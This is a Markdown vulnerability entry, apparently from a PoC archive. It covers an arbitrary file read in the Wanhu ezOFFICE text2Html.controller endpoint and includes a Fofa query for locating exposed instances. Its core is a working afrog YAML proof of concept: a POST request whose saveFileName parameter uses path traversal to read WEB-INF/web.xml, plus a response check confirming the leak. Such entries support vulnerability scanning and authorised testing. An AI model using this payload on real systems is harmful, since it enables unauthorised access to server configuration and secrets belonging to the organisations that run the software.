---
title: 'wanhu-ezoffice-text2html-fileread: 万户协同办公平台ezoffice text2Html接口任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: wanhu-ezoffice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-ezoffice-text2html-fileread.yaml
biupoc_url: https://poc.biu.life/ti/6wIOOgQjgd6K9jS3Rtc4ch2wiEOEyoyUa1z9yoXTl8ndHgsLUoeyOEXmXwYsgSrLVhhhFveoPRUMRJa2lY638EOSDg0_Z6Y-fnJbW_Not0bRK0Uczw5nRgqAjK_CNuftZePYMoMWZZ73JsU_cnS2TRiRpflCD2M
references:
- https://github.com/zan8in/pocwiki/blob/main/%E4%B8%87%E6%88%B7OA-text2Html-%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/Liyu_6618/article/details/135983761
- https://www.ddpoc.com/poc/DVB-2023-5172.html
- https://cn-sec.com/archives/2987895.html
- https://github.com/jjjj1029056414/selfpoc
- https://get-shell.com/1202.html
---

# wanhu-ezoffice-text2html-fileread: 万户协同办公平台ezoffice text2Html接口任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6wIOOgQjgd6K9jS3Rtc4ch2wiEOEyoyUa1z9yoXTl8ndHgsLUoeyOEXmXwYsgSrLVhhhFveoPRUMRJa2lY638EOSDg0_Z6Y-fnJbW_Not0bRK0Uczw5nRgqAjK_CNuftZePYMoMWZZ73JsU_cnS2TRiRpflCD2M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wanhu-ezoffice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户ezOFFICE协同管理平台是一个综合信息基础应用平台。 万户协同办公平台ezoffice text2Html接口存在任意文件读取漏洞。Fofa: app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-ezoffice-text2html-fileread

info:
  name: 万户协同办公平台ezoffice text2Html接口任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    万户ezOFFICE协同管理平台是一个综合信息基础应用平台。 万户协同办公平台ezoffice text2Html接口存在任意文件读取漏洞。
    Fofa: app="万户网络-ezOFFICE"
  reference:
    - https://mp.weixin.qq.com/s/m92W7sM8KWonMvNXbRPFlQ
  tags: wanhu,ezoffice,text2html,fileread
  created: 2024/02/28

rules:
  r0:
    request:
      method: POST
      path: /defaultroot/convertFile/text2Html.controller
      body: saveFileName=123456/../../../../WEB-INF/web.xml&moduleName=html
    expression: response.status == 200 && response.body.bcontains(b'web-app xmlns=') && response.headers["content-type"].contains("text/html")
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-ezoffice-text2html-fileread-万户协同办公平台ezoffice-text2html接口任意文件读取.yaml`](../../pocs/2025/2025_wanhu-ezoffice-text2html-fileread-万户协同办公平台ezoffice-text2html接口任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-ezoffice-text2html-fileread.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E4%B8%87%E6%88%B7OA-text2Html-%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/Liyu_6618/article/details/135983761
- https://www.ddpoc.com/poc/DVB-2023-5172.html
- https://cn-sec.com/archives/2987895.html
- https://github.com/jjjj1029056414/selfpoc
- https://get-shell.com/1202.html
